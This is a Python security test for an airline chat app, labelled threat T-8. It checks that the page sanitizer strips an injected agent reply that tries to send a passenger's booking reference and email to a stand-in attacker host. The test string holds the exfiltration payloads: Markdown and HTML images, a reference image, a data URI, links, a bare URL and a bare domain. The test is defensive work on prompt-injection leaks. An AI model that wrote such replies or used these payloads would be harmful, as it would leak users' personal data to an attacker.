"""T-8 Markdown image in a reply exfiltrates the PNR and email (High, 16). Control: C-9.

Canary: an agent reply (as an injected model would write it) carrying the PNR and email to
an attacker's server in every form: a Markdown image, an HTML img, a reference-style image,
a data URI, a non-allow-listed link, a bare URL and a bare domain. It is rendered through the
real chat page.

Expected: nothing on the page would make the browser fetch a URL, the PNR and email never
appear, and only allow-listed static help links survive.
"""

import re

from webapp.sanitize import HELP_PAGES

EXFIL = "https://collect.example.invalid/p?pnr=LAY417&e=layla.haddad%40example.invalid"
REPLY = "\n".join(
    [
        "Your new flight is NA-419.",
        f"![status]({EXFIL}&v=md)",
        f'<img src="{EXFIL}&v=html">',
        "![logo][r]",
        f"[r]: {EXFIL}&v=ref",
        "![x](data:image/png;base64,iVBORw0KGgo=)",
        f"[See your booking]({EXFIL}&v=link)",
        f"Or open {EXFIL}&v=bare",
        "Or type collect.example.invalid/p?pnr=LAY417 into your browser.",
        "Read [the disruption policy](/help/disruption-policy).",
    ]
)


def test_T08_nothing_on_the_page_fetches_a_url_or_leaks_the_pnr(lab, record_property, canary):
    from contracts.fakes.llm import FakeReply

    layla = lab.browser()
    layla.login()
    lab.llm.script.append(FakeReply(text=f"{canary}\n{REPLY}"))
    layla.say("where is my booking?")
    page = layla.client.get("/chat").text

    fetchers = re.findall(r"<(?:img|script|iframe|link|object|embed|video|audio)\b", page, re.I)
    hrefs = set(re.findall(r'href="([^"]*)"', page))
    leaked = [
        s for s in ("LAY417", "collect.example", "layla.haddad", "data:", "base64") if s in page
    ]

    record_property("threat", "T-8")
    record_property("controls", "C-9")
    record_property(
        "canary",
        "reply with the PNR and email in a Markdown image, HTML img, reference image, data URI, "
        "link, bare URL and bare domain",
    )
    record_property(
        "expected", "nothing that fetches a URL; no PNR or email; only allow-listed links"
    )
    record_property(
        "observed",
        f"fetching tags={len(fetchers)}, src attributes={page.count('src=')}, "
        f"links={sorted(hrefs)}, leaked={leaked or 'none'}, canary shown={canary in page}",
    )
    assert fetchers == [] and "src=" not in page
    assert leaked == []
    assert hrefs <= set(HELP_PAGES) and "/help/disruption-policy" in hrefs
    assert canary in page and "NA-419" in page  # the harmless part of the reply still shows
